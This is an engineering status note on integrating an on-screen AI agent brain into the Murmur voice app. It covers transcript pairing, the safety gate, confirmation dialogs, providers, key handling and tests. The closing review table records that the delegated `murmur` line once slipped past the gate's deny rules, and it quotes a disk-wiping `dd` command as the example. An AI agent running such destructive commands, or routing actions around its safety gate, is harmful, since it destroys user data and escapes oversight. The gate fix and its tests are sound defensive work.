# integration: status

**Built, checked on Linux, not yet run on a Mac or a Windows PC.** Murmur can now send voice commands to the ported
brain behind an off-by-default setting, **Use the new agent brain**, on the Mac and on Windows (and Linux). With the
setting off, nothing changes. Dictation is never touched either way.

Both apps run the brain the same way Starling does. Two halves are joined in process instead of over a WebSocket:

- **The client:** Starling's own client (screen frames, keyboard and pointer, the takeover tap, Esc twice).
- **The brain's `Session`:** the planner loop, the safety gate, tasks and memory.

Murmur's own agent stays reachable from the brain through one extra line, `murmur "<request>"` (below).

## Entry points (for the voice pipeline)

Every command starts with `run`, which may be given a partial transcript (an early start). The final transcript goes
to `update` (Mac) or `final_transcript` (Windows) while the task runs.

### Mac (`Sources/MurmurScreenAgent/MacScreenAgent.swift`, module `MurmurScreenAgent`)

```swift
@MainActor public final class MacScreenAgent {
    public init()
    public var isRunning: Bool { get }
    public func run(_ request: String, model: ScreenAgentModel, key: @escaping @Sendable (String) -> String?,
                    host: ScreenAgentHost, memory: String? = nil, dryRun: Bool = false,
                    delegate: MurmurDelegate? = nil, runID: Int? = nil) async -> String
    public func newRun() -> Int                    // reserve the press's id before its run starts
    public func discard(run: Int)                  // that run won't start (returned early): drop its pending final
    @discardableResult public func update(final text: String, run: Int? = nil) async -> ScreenAgentCorrection
    public func stop()
}
public enum ScreenAgentCorrection: String, Sendable { case kept, restarted, steered, pending, notRunning }
public typealias MurmurDelegate = @Sendable (_ request: String, _ shouldStop: @escaping @Sendable () -> Bool) async
    -> (answer: String, error: String?)
```

- **`run`** returns the text to show when the task ends (done, stopped, failed, refused).
- **The wiring is already in VoiceKit.** `DictationController.runOnNewAgentBrain(_ text:)` builds:
  - the model, the key lookup, the HUD host and the memory;
  - the delegate to CommandAgent;

  and shows the answer. The voice pipeline reserves a run id with `newRun()` when the press starts, calls it from
  `on_intent` with the partial transcript and that id, and calls `screenAgent.update(final:run:)` from `on_final`.
  `stop()` is already called on Esc, Stop Command and a new command.
- **A final transcript is tied to its press.** One that comes before its run has begun is kept only for the newest
  reserved id, for at most 30 s, and only that run takes it. It is dropped when a run ends, when `stop()` is called,
  and when `runOnNewAgentBrain` returns early (no key, no permission, the Murmur Agent path: `discard(run:)`). A
  final with no run under way and no matching reservation is `notRunning` and is never stored, so it can't start an
  unrelated later run with old words.

### Windows / Linux (`shell/src-tauri`)

```rust
// commands/mod.rs: the command path. With the setting on it runs on the new brain.
impl Assistant {
    pub fn run(&self, text: &str, spot: &Spot, front: Option<(isize, String, String)>, explicit: bool,
               log: &(dyn Fn(&str) + Sync));                          // = run_as(new_run(), ...)
    pub fn new_run(&self) -> RunId;                                    // reserve the id before the thread starts
    pub fn run_as(&self, run: RunId, text: &str, spot: &Spot, front: Option<(isize, String, String)>, explicit: bool,
                  log: &(dyn Fn(&str) + Sync));
    pub fn final_transcript(&self, run: RunId, text: &str);            // may arrive before run_as has begun
    pub fn stop(&self) -> bool;
}
pub struct RunId(pub(crate) u64);
pub struct Finals; // give(run, text) / take(run): the pairing, unit-tested

// screen_agent.rs: what Assistant::run_as calls. It blocks and runs its own tokio runtime.
pub fn run(request: &str, model: &BrainModel, keys: KeyLookup, memory: Option<&str>, dry_run: bool,
           stopped: &dyn Fn() -> bool, final_request: &dyn Fn() -> Option<String>,
           delegate: Option<MurmurDelegate>, confirm: Option<ConfirmUi>,
           progress: &dyn Fn(&str), log: &dyn Fn(&str)) -> String;
pub type MurmurDelegate = Arc<dyn Fn(&str, &dyn Fn() -> bool) -> Result<String, String> + Send + Sync>;
pub type ConfirmUi = Arc<dyn Fn(&str, Box<dyn FnOnce(bool) + Send>) -> DialogCloser + Send + Sync>;  // non-blocking
pub type DialogCloser = Box<dyn FnOnce() + Send>;                                            // closes that dialog
pub enum Correction { Kept, Restarted, Steered, Unchanged }
pub fn same_words(a: &str, b: &str) -> bool;
```

**The run id is explicit, so the pairing doesn't depend on timing.**

- `dictation/mod.rs` reserves it with `new_run()` when the first words arrive, before the command's thread starts.
- It runs the command with `run_as(run, …)` and sends `final_transcript(run, …)` for the final words.
- A final that arrives before the run has begun waits in `Finals` and is taken on the run's first poll.
- A final for any other run is never taken.

The test `dictation::voice::a_final_transcript_that_comes_before_its_run_has_started_still_pairs_with_it` covers this.
The audio agent's 5 voice tests still pass.

### Starting early, then correcting with the final transcript

The partial and final transcripts are compared by their words: case, punctuation and spacing don't count.

| Final transcript | Mac | Windows / Linux |
|---|---|---|
| Same words | `kept`: the task goes on | `Kept` |
| Different, and no step has acted yet (only note/say/done/task/wait so far) | `restarted`: stopped and started again with the final words, under the same awaiting `run` | `Restarted`: the same |
| Different, after a step acted | `steered`: the running planner gets the final words as a hint for its next turns. It never starts again, which could repeat what was done. | `Steered`: the same, through `Session::steer` (below). `Unchanged` only when no planner is running to take it (an instant command). |
| Its run hasn't begun yet | `pending`: that run (same id) begins with the final words | waits in `Finals` for that `RunId` |
| No task running | `notRunning` | the final is ignored |

**How the Windows steer works.**

- `screen_agent` now builds the `Session` itself and serves it with `server::serve`, the body `connection` uses, so it
  keeps a handle.
- `Session::steer(hint)` hands the hint to the running task's planner, through `SessionPlanner::steer`.
  - That method defaults to false.
  - `SessionBrain` pushes the hint onto the loop's hints, which are read again every turn.
  - It is false unless a task is running: a cancelled job's planner never takes it.
- The hint text is the Mac's.
- Test: `server_flows::steer_reaches_the_running_planner_only`.

## Routing (with the setting on)

Every voice command goes to the brain, as in Starling. Only plain dictation stays on Murmur's dictation path.

- **Mac:** `DictationController`'s command branch calls `runOnNewAgentBrain` instead of `agent.run` (CommandAgent).
- **Windows / Linux:** `Assistant::run_as` calls `run_on_new_brain` instead of agent.rs. The rest of `run_as` (learned
  rules, questions, self-improvement) is skipped.
- **The setting:**
  - Mac: Home → Commands → "Use the new agent brain" (`UserDefaults` `useNewAgentBrain`).
  - Windows: Settings → Commands & AI → "Use the new agent brain" (`newAgentBrain` in the settings file).
- **Dry run** (plan and gate every step, post no input, hand nothing to Murmur's agent):
  - Mac: `defaults write com.copico.Murmur newAgentBrainDryRun -bool YES`.
  - Windows: set the environment variable `MURMUR_NEW_BRAIN_DRY_RUN=1`.

## Murmur's features: the `murmur "<request>"` line

With the setting on, the planner gets one more line: `murmur "find my tax file"`. It hands the request, in plain words,
to Murmur's existing agent, which carries it out with all its tools:

- **Mac:** CommandAgent, through `DictationController.runForNewAgentBrain`.
- **Windows:** agent.rs, through `Assistant::run_for_brain`.

Its answer comes back to the planner as that step's feedback (`murmur "…" answered: '…'`), so nothing becomes unreachable:

| Murmur's feature | How the brain reaches it |
|---|---|
| Find files (`search_files`, DigUp search), open and attach files | `murmur "…"` |
| Memory (what you told Murmur, what it noticed) | Starling's memory slot (`memory.set`, a private hint), and `murmur "…"` to recall or remember |
| Meetings (questions about meeting notes) | `murmur "…"`. Meeting notes themselves are a separate feature and unaffected. |
| Quick commands, Mac / PC actions (volume, brightness, Wi-Fi, Bluetooth, lock, media), Shortcuts, AppleScript, shell | `murmur "…"` |
| Browser tools (tabs, read page, site and web search), whole-page and PDF reading | `murmur "…"` |
| Messaging (`send_message`, `reply`, `write_in_app`), coding helpers, skills, connectors (calendar, reminders) | `murmur "…"` |
| Learn from mistakes, follow-up questions (Windows `improve.rs`, `Question`) | Skipped while on. The delegated agent.rs run does not reflect either. |

How it is built, the same in both ports:

- **Grammar:** a default-empty registry of app verbs in the line parser (`STCommands.appVerbs`; Rust
  `starling_lines::commands::set_app_verbs`). Murmur registers `murmur` only for a run with the setting on, and clears it
  after. With nothing registered, the grammar is Starling's: a `murmur` line is prose.
- **Loop:** an `AppLines` hook on the brain (`Brain.appLines`; Rust `BrainState.app_lines` / `BrainParts.app_lines`), nil
  by default. `_dispatch` runs an app line through `_appLine` / `app_line`, next to how `point` is special-cased.
- **Gate:** a `murmur` line is gated like any other line, through the same `assess` → `finalize` path. That covers the
  gate's rules, the user's confirmation, and the confirmations-off policy. The confirmation is Murmur's confirm panel on
  the Mac, and on Windows the same Yes / Cancel dialog agent.rs uses (below). Because the gate's
  screen checks know only Starling's verbs, two checks are added for app lines:
  - the gate's own decider is asked its risk question about the request (`Proposed action: murmur "…"`), with the
    gate's threshold;
  - a request with a risky word (send, delete, pay, credentials: the gate's own `isRisky` list) always asks.

  A declined line is never handed over, and its feedback says it was refused. Murmur's agent then keeps its own
  confirmations for what it does.
- **Dry run:** nothing is handed over. The feedback says so.
- **Prompt:** the ported prompt and its fixtures are unchanged. The addition is a hint that starts
  `[Murmur: one more line]`, given to the planner as one of its hints.
  - It is only on brains built with app lines, which `SessionEnv.appLines` (Swift) or `loop_factory_with(…, Some(app))`
    (Rust) supply.
  - Only Murmur supplies them, only with the setting on, and only for planning brains outside Guide.
- **Session pieces:** Swift `SessionEnv.appLines` sets the brain's app lines and hint in `Session.brain()`. Rust
  `loop_factory_with` does the same, and `WireGate` forwards `app_line_risk` to its `SafetyGate`.

**Stop reaches a delegated run already under way, on both platforms.**

- The brain hands the app `shouldStop`: its kill switch, or its interrupt (a takeover).
- **Mac:**
  - `runForNewAgentBrain` watches `shouldStop` every 200 ms and stops its CommandAgent.
  - A cancel of the brain's task, when the session closes, also stops it (`withTaskCancellationHandler`).
- **Windows:**
  - `run_for_brain` gives agent.rs's host a second stop, `Pc.also_stops`.
  - agent.rs's own `stopped()` check, between steps and tools, now ends on the brain's stop as well as on Esc and Stop
    Command.
- Tests: `the_brains_stop_reaches_a_murmur_run_under_way` (Rust) and
  `testTheBrainsStopReachesAMurmurRunUnderWay` (Swift). A fake Murmur agent works until it is told to stop, and the
  kill switch is tripped mid-run.

## Confirmations on Windows

The safety gate's questions, `murmur` lines included, go to the dialog Murmur already uses for agent.rs's risky actions:
`tauri_plugin_dialog`'s Yes / Cancel warning, titled "Go ahead?", with the gate's summary.

- **Client:** the new `ConfirmPolicy::App` in starling-client-core. It no longer answers by policy: each
  `confirm.request` waits in `Client::take_confirms()` until the app calls `Client::confirm_reply(id, approved)`. A
  stopped client always says no.
- **Shell:** the dialog is shown with its non-blocking `show(callback)`, so the task's loop keeps watching Esc while it
  is up.
- **Timeout:** each question waits the brain's countdown, capped at 30 s (`CONFIRM_WAIT`). No answer by then is a no.
  - **The dialog then closes.** The shell finds Murmur's own "Go ahead?" window (`EnumWindows`, same process, exact
    title) and posts `WM_CLOSE`, which answers Cancel and is ignored as late.
  - The pill says "Timed out, nothing was done".
  - Dialogs still up when the task ends (done, stopped, Esc) are closed the same way (`Asking`'s `Drop`).
  - An answer after the deadline is dropped, because the brain already has its no (`screen_agent::Asking`).
- **Refused only without a UI:** `run(..., confirm: None)` keeps the old Deny policy.
- **Tests:**
  - `session_fake::an_app_confirmation_waits_for_the_users_answer` (client-core);
  - `screen_agent::the_users_answer_goes_back_and_a_question_out_of_time_is_a_no_and_its_dialog_closes` (shell);
  - `screen_agent::questions_still_up_when_the_task_ends_have_their_dialogs_closed` (shell).
- **Checked:** the Windows-only `close_dialog` is type-checked by the `x86_64-pc-windows-msvc` cross-check (a planted
  error in it was caught). It has not run on Windows yet.
- **Linux:** a timed-out dialog stays until it is dismissed (no `WM_CLOSE` there), and its answer is ignored.

## The model (providers)

The brain uses the AI chosen for commands:

- **Ollama:** `ollama:<model>`.
- **Claude:** `anthropic:<model>`.
- **OpenAI:** `openai:<model>`.
- **Sarvam with your own key:** `sarvam:<model>`, the brain's own built-in Sarvam provider (providers.md). The
  integration no longer registers its own OpenAI-compatible adapter for it.

Keys come only from Murmur: the Keychain on the Mac, the Credential Manager on Windows. They are read through the
brain's app key lookup. On the Mac the config's environment is empty. On Windows, `config::set_app_settings_only` drops
`STARLING_*` and key-shaped variables (`*_API_KEY`, `*_KEY`, `*_TOKEN`, `*_SECRET`) from what the brain reads, so
`OPENAI_API_KEY` or `STARLING_OPENAI_BASE_URL` change nothing; proxy settings still apply. Every key handed over is
also scrubbed from errors and logs by value (`STRedact.rememberSecret` / `redact::remember_secret`). The safety gate's
risk questions use the offline checker.

- **Murmur Cloud is never used by the brain**, not even text-only. Element text is still screen content, and Murmur's
  promise is that only dictation and commands go to the cloud. With Murmur Cloud chosen for commands, the brain uses the
  model on this machine, as meetings and memory already do. A `murmur "…"` line runs Murmur's own agent under its own
  rules, so a Murmur Cloud choice applies there as it always did.
- **Text-only models** (Sarvam): the provider never sends frames, and the prompt says so.
  - It adds `NO_IMAGES_NOTE`: no screenshot is attached, so work from the element table and prefer element commands.
  - "attached screenshot" and "fresh screenshot" become screen and element-table wording.
  - The context's line reads `Screen (no screenshot attached: text only): WxH px`.
  - This is behind `supportsImages` / `supports_images()`. Every recorded fixture uses an image-capable provider and
    passes unchanged. Tests: Swift `BrainPromptTests.testATextOnlyModelIsToldThereIsNoScreenshot`, Rust
    `brain_prompt::a_text_only_model_is_told_there_is_no_screenshot`.
  - **Limitation:** in Murmur's full-screen mode the session builds an element table only for a target app, which
    Murmur does not set. So a Sarvam planner has little screen to see, and the `murmur "…"` line (Murmur's agent reads
    the screen as text) is its main way to act. For screen tasks, choose a vision model.
- **Murmur Agent (the built-in llama.cpp model) can't be used:** it is reached through Murmur's engine, not a chat API.
  Both apps say so in the answer card instead of failing.
- **Anthropic organization workspace:** the brain's Anthropic provider does not send `anthropic-workspace-id`.

## Files

Created:

- `Sources/MurmurScreenAgent/ScreenAgentBrain.swift`: StarlingBrain only, Linux-tested.
  - `ScreenAgentModel`, `ScreenAgentBrain`: config, keys, `sameWords`, `refusal`.
  - `MurmurDelegate`, `MurmurLines`.
  - `ScreenAgentHost`.
  - `BrainInbox`.
  - `BrainLink`: the Hub's connection loop (first-message rule within 10 s, `bad_event` / `missing_key` /
    `dry_run_only`).
- `Sources/MurmurScreenAgent/MacScreenAgent.swift`: `ImageIOJPEGCodec`, `ScreenAgentCorrection`, `MacScreenAgent`
  (ClientSession ↔ BrainLink ↔ Session).
- `shell/src-tauri/src/screen_agent.rs`: the same on starling-client-core with starling-windows or starling-linux
  backends, plus `MurmurLines`.
- Tests:
  - `Tests/StarlingBrainTests/BrainAppLinesTests.swift` (6);
  - `shell/starling/clients/brain/agent/tests/brain_app_lines.rs` (6).

  Both use a fake Murmur agent and cover:
  - the grammar unchanged by default;
  - the answer as feedback;
  - a risky request declined and never handed over;
  - a confirmed one handed over;
  - a dry run hands nothing over;
  - an error as feedback.

Changed in the apps:

- `Package.swift`:
  - the `MurmurScreenAgent` target (StarlingBrain, StarlingClient, StarlingCore), a dependency of VoiceKit;
  - VoiceKit now also depends on StarlingBrain directly, added by the audio agent.
- `Sources/VoiceKit/DictationController.swift`:
  - the setting and the dry-run key;
  - `runOnNewAgentBrain`, `runForNewAgentBrain` (the CommandAgent delegate), `newBrainMemory`, `chatBase`;
  - `screenAgent.stop()` on Esc, Stop Command and a new command.
- `Sources/MurmurApp/Home.swift`: the switch.
- `shell/src-tauri/Cargo.toml`:
  - `starling-brain` and `starling-client-core`;
  - `starling-windows` on Windows;
  - `starling-linux` on Linux.
- `shell/src-tauri/Cargo.lock`: the starling crates were added, and these pins moved, because the starling workspace
  pins exact versions:
  - serde 1.0.229 → 1.0.230;
  - serde_json 1.0.154 → 1.0.157;
  - regex 1.13.1 → 1.13.2;
  - zbus 5.19.0 → 5.13.2, with zbus_macros pinned back to 5.13.2 to match.
- `shell/src-tauri/src/`:
  - `screen_agent.rs`: `ConfirmUi`, `DialogCloser`, `Asking`, `CONFIRM_WAIT`, `TIMED_OUT`, `steer_hint`,
    `Correction::Steered`, and the session made here and served with `serve`.
  - `main.rs`: `mod screen_agent`, the `newBrain` choice.
  - `settings.rs`: `new_agent_brain`.
  - `commands/mod.rs`:
    - `Choices.new_brain`;
    - `run_on_new_brain`, `run_for_brain`;
    - `RunId`, `Finals`, `new_run`, `run_as`, `final_transcript(run, text)`;
    - `Pc.quiet`, `Pc.also_stops`;
    - the confirm dialog handed to `screen_agent::run`, with `CONFIRM_TITLE` and `close_dialog`;
    - `info().newBrain`.
  - `ai/mod.rs`: `SARVAM` made `pub(crate)`.
  - `dictation/mod.rs`: `voice_run`. The call site reserves the run id.
  - `dictation/voice.rs`: the ordering test.
- `shell/ui/window.html`, `shell/ui/assistant.js`: the switch.

Changed in the ported code. Each change is small, and off unless the app turns it on:

- **Session key check, both ports.** `Session.requireKey` / `Session::require_key` now read the key as the providers do:
  the environment, then the app's key lookup.
- **Line grammar:** the app-verb registry.
  - `Sources/StarlingBrain/Commands.swift`: `STCommands.appVerbs`, `MAX_APP_CHARS`.
  - `shell/starling/clients/brain/lines/src/commands.rs`: `set_app_verbs`, `app_verbs`, `is_app_verb`,
    `MAX_APP_CHARS`. These are re-exported from `starling_brain::commands`.
- **Loop:**
  - `AppLines`, `AppLineResult` / `AppLineRisk`, the brain's `appLines`, `_appLine` / `app_line`.
  - `BrainGate::app_line_risk`: Rust only, with a default; Swift reads the concrete `SafetyGate`.
  - The `images` flag passed to the prompt.
  - Files: `Brain/Loop.swift`, `brain/loop.rs`.
- **Prompt:** `NO_IMAGES_NOTE`, and `images` in `systemPrompt` / `buildContext` (Swift) and `PromptOptions` /
  `ContextArgs` (Rust). Files: `Brain/Prompt.swift`, `brain/prompt.rs`.
- **Session:**
  - Swift: `SessionEnv.appLines`, and `Session.brain()` sets it with its hint.
  - Rust: `loop_factory_with`, which `loop_factory` calls with None, and `WireGate::app_line_risk`.
- **StarlingClient:** `BrainConnection`'s in-process mode, and the `SessionEvents.confirm` hook.
- **starling-client-core:**
  - `ConfirmPolicy::App`, `Client::take_confirms`, `Client::confirm_reply` (`core/src/safety.rs`, `core/src/session.rs`).
  - The default is still Deny.
- **Rust server:**
  - `SessionPlanner::steer` (default false), with `SessionBrain` implementing it (`server/session.rs`,
    `server/dispatch.rs`).
  - `Session::steer`.
  - `server::serve`, which `connection` now calls (`server/mod.rs`).

## Checks run (Linux)

- **Swift:**
  - The whole StarlingBrain test target: **624 tests, 0 failures**, recorded fixtures and `AudioVoiceTests` included
    (the earlier abort in `VoiceTask.deinit` is fixed).
  - `MurmurScreenAgentTests`: **9, 0 failures** (Live mode's 5 and the screen agent's 4).
  - VoiceKit's tests need AppKit and run only on a Mac.
  - `MacCheck` type-checks both MurmurScreenAgent files against a stub of StarlingClient's signatures.
  - `MSASmoke` runs BrainLink on the real Session:
    - the first-message rule, `bad_event` and `missing_key`;
    - Murmur's key starting a task;
    - `MurmurLines` registration and its delegate round trip;
    - Sarvam through the `sarvam:` provider.
- **Rust (`starling-brain`, `starling-lines`, `starling-client-core`):** all pass.
  - `brain_app_lines` (7, with the stop test) and `brain_loop` (13, the recorded fixtures).
  - `brain_prompt` (7) and `sarvam` (7).
  - `server` (6), `server_flows` (16, with the steer test) and the lines crate (10).
  - client-core (54, with the app-confirmation test).
  - Clippy has no warnings in the changed code. rustfmt is clean for the changed code; other files in the crate were
    already off-format before this work.
- **The Tauri app:**
  - `cargo check` passes for Linux and for `x86_64-pc-windows-msvc` (xwin/clang-cl).
  - `cargo test screen_agent dictation::voice`: 9/9. That is the audio agent's 5, the ordering test, the two
    confirm-dialog tests and the steer-hint test.
  - Earlier, a scratch binary ran `screen_agent::run` under Xvfb in dry run, end to end: client, connection, Session,
    planner and gate.
- **Not run:** anything on a real Mac or Windows screen. `DictationController` (VoiceKit) compiles only on a Mac.

## What to build and verify on the Mac

1. Build: `./build.sh`, then `open build.noindex/Murmur.app`. Or in Xcode, the MurmurApp scheme.
   - This compiles MurmurScreenAgent, VoiceKit (`runOnNewAgentBrain` and `runForNewAgentBrain`) and StarlingClient's
     in-process mode for real.
2. Permissions: Screen Recording, Accessibility and **Input Monitoring**. Drive mode refuses to start without the
   takeover tap.
3. Dry run first: `defaults write com.copico.Murmur newAgentBrainDryRun -bool YES`. Turn on Home → Commands → "Use the
   new agent brain".
   - Say "open TextEdit and write a note about rain".
   - The HUD should show steps, the answer panel the outcome, and nothing should be typed.
   - A `murmur` line, if the planner writes one, should say it was not handed over.
4. Live: `defaults delete com.copico.Murmur newAgentBrainDryRun`. Then, with each of Ollama, Claude, OpenAI and Sarvam:
   - The task runs and the answer shows.
   - Esc twice stops it, and held keys are let go.
   - A risky step brings up Murmur's confirm panel. "No" stops it.
   - With no key, the answer says to add it in Murmur's settings.
5. Murmur's features through the brain, which should show "Murmur: …" in the HUD and continue from Murmur's answer:
   - "find my latest tax PDF and open it";
   - "set the volume to 30 percent";
   - "what did we decide in yesterday's meeting";
   - "message Priya that I'm late". This must ask first (confirm panel), and "No" must mean nothing is sent.
6. Sarvam: the planner gets no screenshot. Check that it uses `murmur "…"` for most things, and that its answers make
   sense.
7. With Murmur Cloud chosen for commands, the brain uses the local model. With Murmur Agent as the local model, the
   answer says it can't be used yet.
8. Voice, early start: say a long command and watch the log. The final transcript is `kept`, `restarted` (before
   anything acted) or `steered`.
9. Turn the setting off: commands go through CommandAgent exactly as before, and dictation is unchanged throughout.

## What to build and verify on Windows

1. Build: `powershell -ExecutionPolicy Bypass -File scripts\windows-build.ps1`.
2. Settings → Commands & AI → "Use the new agent brain".
3. Check, first with `MURMUR_NEW_BRAIN_DRY_RUN=1` and then without:
   - the steps in the pill;
   - the answer card;
   - Esc and Stop Command;
   - a missing key;
   - Murmur Cloud falling back to the local model.
4. Confirmations:
   - A risky step brings up the "Go ahead?" Yes / Cancel dialog. Yes runs it; Cancel stops it.
   - Leaving it unanswered for 30 s counts as no. The dialog closes by itself and the pill says "Timed out, nothing was
     done".
   - Pressing Esc twice while a dialog is up closes it too.
   - Esc still works while the dialog is up.
5. Try the same `murmur` requests as on the Mac:
   - The pill shows "Murmur: …" while agent.rs works, and agent.rs's own answer card stays closed.
   - "message Priya that I'm late" asks first.
   - Esc twice while agent.rs is mid-way stops it too.
6. Voice with the command key held: a long command started early is `Restarted`, `Kept` or `Steered`, as the log shows.

## Live mode (realtime voice)

**Built and checked on Linux, not yet run on a Mac or a Windows PC.** A third choice next to Murmur's agent and the new
agent brain: the command key starts a Live session (the brain's `live/`: OpenAI Realtime, Gemini Live or Qwen Omni).
The microphone streams to the model, the screen goes as frames, and the model acts while you talk through the brain's
LiveAgent (act, draw, find, check, delegate a task), every line through the same safety gate and confirm dialog as
commands. It runs until **Esc twice**, the key again, or the model hanging up. **Murmur Cloud is never used for Live**
(the models are only those three, with your own key). Dictation is unchanged.

### Mac

- **Setting:** Home → Commands → "Use the new agent brain" is now a picker: Murmur's agent / The new agent brain /
  Live mode (realtime voice) (`CommandEngine`, stored as `commandEngine`; the old `useNewAgentBrain` switch still
  reads as the new agent brain). With Live mode chosen, two more rows: "Live mode model" (a picker with a "Key…"
  button that asks for the key and keeps it in the Keychain: accounts `openai`, `gemini`, `dashscope`; OpenAI's is the
  key commands already use) and "Live mode speaks" (the model's voice; off: transcripts in the pill).
- **Keys:** the talk key with ⌃ (the command modifier) starts Live; any press of the talk key while Live runs ends it;
  Esc twice ends it (the Starling client's kill switch, and Murmur's own key monitor as a backup). A single Esc does
  not.
- **Code:**
  - `Sources/MurmurScreenAgent/LiveMode.swift` (StarlingBrain only, Linux-tested): `CommandEngine`, `LiveModel`
    (spec, key vendor, display), `LiveMode.config` (keys from Murmur only, the offline checker, the grounder only for
    Gemini), `LiveMode.endMessage`.
  - `Sources/MurmurScreenAgent/MacLiveAgent.swift`: `MacLiveAgent.run(model:key:host:speak:)` / `stop()`: StarlingClient's
    ClientSession and the brain's Session joined by BrainLink (as MacScreenAgent), `startLive(provider:)` once the
    session is made, StarlingClient's `MicStreamer` (24 kHz PCM16, 40 ms chunks) to `sendAudio` once `live.state` is on,
    the HUD fed by transcripts, steps and `say`, Murmur's confirm panel for the gate.
  - `Sources/VoiceKit/DictationController.swift`: `commandEngine`, `liveModel`, `liveSpeaks`, `liveHasKey`,
    `askForLiveKey`, `toggleLive`, `stopLive`, the key handling above.
  - `Sources/MurmurApp/Home.swift`: the picker and the two rows (and `import MurmurScreenAgent`).
  - `Package.swift`: MurmurApp depends on MurmurScreenAgent; new test target `MurmurScreenAgentTests`.
- **Tests:** `Tests/MurmurScreenAgentTests/LiveModeTests.swift` (5): the setting's migration, the models' specs and
  config, the end messages, and the brain side of a Live session as MacLiveAgent drives it (BrainLink, a real
  Session, a fake realtime socket and Murmur's key lookup): live.state on with the key as `Bearer`, Esc twice (the
  client's nack) ends it with nothing to show, and no key for each model says where to add it and opens no socket.
  Run on Linux in a package that compiles the MurmurScreenAgent files against a stub of StarlingClient's signatures,
  which also type-checks `MacLiveAgent.swift` and `MacScreenAgent.swift`. VoiceKit and Home.swift compile only on a Mac.

### Windows (and Linux)

- **Code:**
  - `src/screen_agent.rs`: `LiveModel`, `live_config`, `live_end_message`, `to_pcm24k`, `LiveMic`, and
    `run_live(model, keys, mic, confirm, speak, stopped, progress, log)`: starling-client-core's `Client` with the PC's
    backends and the brain's `Session` in this process (Live started by the session's own factory), `live.start` /
    `live.stop` and the microphone's media frames on the connection, a frame every 0.5 s, the gate's questions to the
    dialog, `live.state` and `live.transcript` read on the way to the client (the client core has no Live events).
  - `src/dictation/mod.rs`: the dictation key with Alt starts Live when Live mode is on (the recording is dropped);
    any press of the key ends it; `start_live` / `stop_live`; the state for Settings (`liveMode`, `liveModel`,
    `liveSpeaks`, `liveRunning`, `liveModels` with `hasKey`). The confirm dialog is the commands' "Go ahead?" Yes /
    Cancel. A question out of time is a no, and its dialog is closed through the same `DialogCloser`
    (`commands::close_dialog`, now `pub(crate)`). Dialogs still up when Live ends are closed too.
  - `src/dictation/audio.rs`: `Recording::stop_keeping` (Live streams for minutes; nothing is kept for `finish`).
  - `src/settings.rs`: `live_mode`, `live_model`, `live_speaks`. `src/main.rs`: `set_dictation` takes `liveMode`,
    `liveModel`, `liveSpeaks` and `liveKey` (`{model, key}`, saved in the Credential Manager as `Murmur/gemini`,
    `Murmur/dashscope`, or `Murmur/openai`).
- **Settings UI** (`shell/ui/window.html`, `shell/ui/assistant.js`; Settings → Commands & AI, in the existing row
  style):
  - **The picker.** "Use the new agent brain" is now a picker: Murmur's agent / The new agent brain / Live mode
    (realtime voice).
    - It shows "live" when `liveMode` is on, else "brain" when `newBrain` is on, else Murmur's agent.
    - Choosing one turns the others off: `set_dictation("liveMode", …)`, then `set_assistant("newBrain", …)`.
    - A line under it says what the choice does.
  - **"Live mode model"** (shown with Live mode on):
    - a picker from `dictation_info().liveModels` (`set_dictation("liveModel", id)`);
    - a password field with Save, which calls `set_dictation("liveKey", {model, key})`. The key goes to the
      Credential Manager; an empty key removes it.
    - The key is never shown back. The field is cleared after Save, and the row only says whether a key is saved
      (`hasKey`) and where to get one.
  - **"Live mode speaks"** (shown with Live mode on): a switch for `set_dictation("liveSpeaks", …)`.
  - assistant.js loads `dictation_info` beside `assistant_info`, and the switch `ai-new-brain` is gone.
- **Tests:** `screen_agent::tests` (4 new): the models and messages; Live streams the microphone until stopped (fake
  backends, the brain's fake live model, a fake microphone; the microphone stops with the session); Live ends on Esc
  twice (the fake monitor); no key says where to add it and never opens the microphone, for each model.
- **Results:**
  - The shell's whole suite passes (194, 6 ignored), with the confirm-dialog tests covering Live's dialogs.
  - `cargo check` passes for Linux and `x86_64-pc-windows-msvc`. `node --check` passes for assistant.js.
  - **Flaky:** the audio agent's `dictation::voice::tests::without_a_model_the_command_starts_on_the_final_words` failed
    once in a full parallel run (timing under load). It passes alone (3/3) and in the next full run.

### What to verify on the Mac

1. Home → Commands → "Use the new agent brain" → Live mode. Pick Gemini Live, press "Key…", paste a Gemini key.
2. Hold the talk key with ⌃: the pill says Live is starting, then "Gemini Live is listening · Esc twice stops".
   Screen Recording, Microphone, Accessibility and Input Monitoring must be allowed.
3. Say "open Safari and search for the weather in Bangalore". The pill should show what you said and each step; the
   steps should happen while you are still talking. Interrupt it mid-reply: it should stop and listen.
4. A risky step ("send this message") brings up the confirm panel; "No" means nothing is done.
5. Esc twice ends Live (nothing shown); pressing the talk key again ends it too. Held keys are let go.
6. The same with OpenAI Realtime (the commands' OpenAI key) and Qwen Omni (a DashScope key).
7. With no key for the chosen model: the key prompt appears; cancelling it leaves Live off.
8. "Live mode speaks" on: the model's voice plays; off: only the pill.
9. Switch back to "The new agent brain" and "Murmur's agent": commands behave as before; dictation never changes.

### What to verify on Windows

1. Settings → Commands & AI → "Use the new agent brain" → Live mode (realtime voice). The model row and "Live mode
   speaks" appear.
   - Pick Gemini Live, paste a key, Save: "Saved.", the field empties, and the row says a key is saved.
   - The key is never shown again.
   - Switching back to Murmur's agent or the new agent brain hides the rows and turns Live off.
2. Hold the dictation key with Alt: Live starts; speak a task; the pill shows the transcript and the steps.
3. Esc twice ends it; the key again ends it; a risky step asks with "Go ahead?". Leave it unanswered for 30 s: the
   dialog closes by itself and the pill says "Timed out, nothing was done".
4. Behind a proxy: set `HTTPS_PROXY` (or a SOCKS proxy in Windows' Internet Settings, or `ALL_PROXY=socks5h://…`)
   and check that Live still connects; with the proxy unreachable the pill says why.
5. With no key: the pill says Live needs the key, and nothing starts.

## Fixes from the independent review

| # | What was wrong | Fixed | Tests |
|---|---|---|---|
| 1 | A `murmur` line skipped the gate's deny rules (`murmur "run dd if=/dev/zero of=/dev/disk0"` was allowed), and delegated runs didn't treat the request as screen text | The request runs through the gate's own rule check as typed text: dangerous shell text is denied, "starts another agent" denies or asks, and a line break asks (`ruleCheck(asTyped)` / `BrainGate::app_line_rules`). Delegated runs start with screen text in play: CommandAgent's `delegated` sets `sawScreenText`; agent.rs's `set_screen_text(true)` makes network commands (`ping`, `nslookup`, `Resolve-DnsName`, `curl` …) ask even when read-only (`shell::reaches_network`). | Swift `testARequestWithDangerousShellTextIsDeniedAndNeverHandedOver`; Rust `a_request_with_dangerous_shell_text_is_denied_and_never_handed_over`; shell `commands_that_reach_the_network_are_known` |
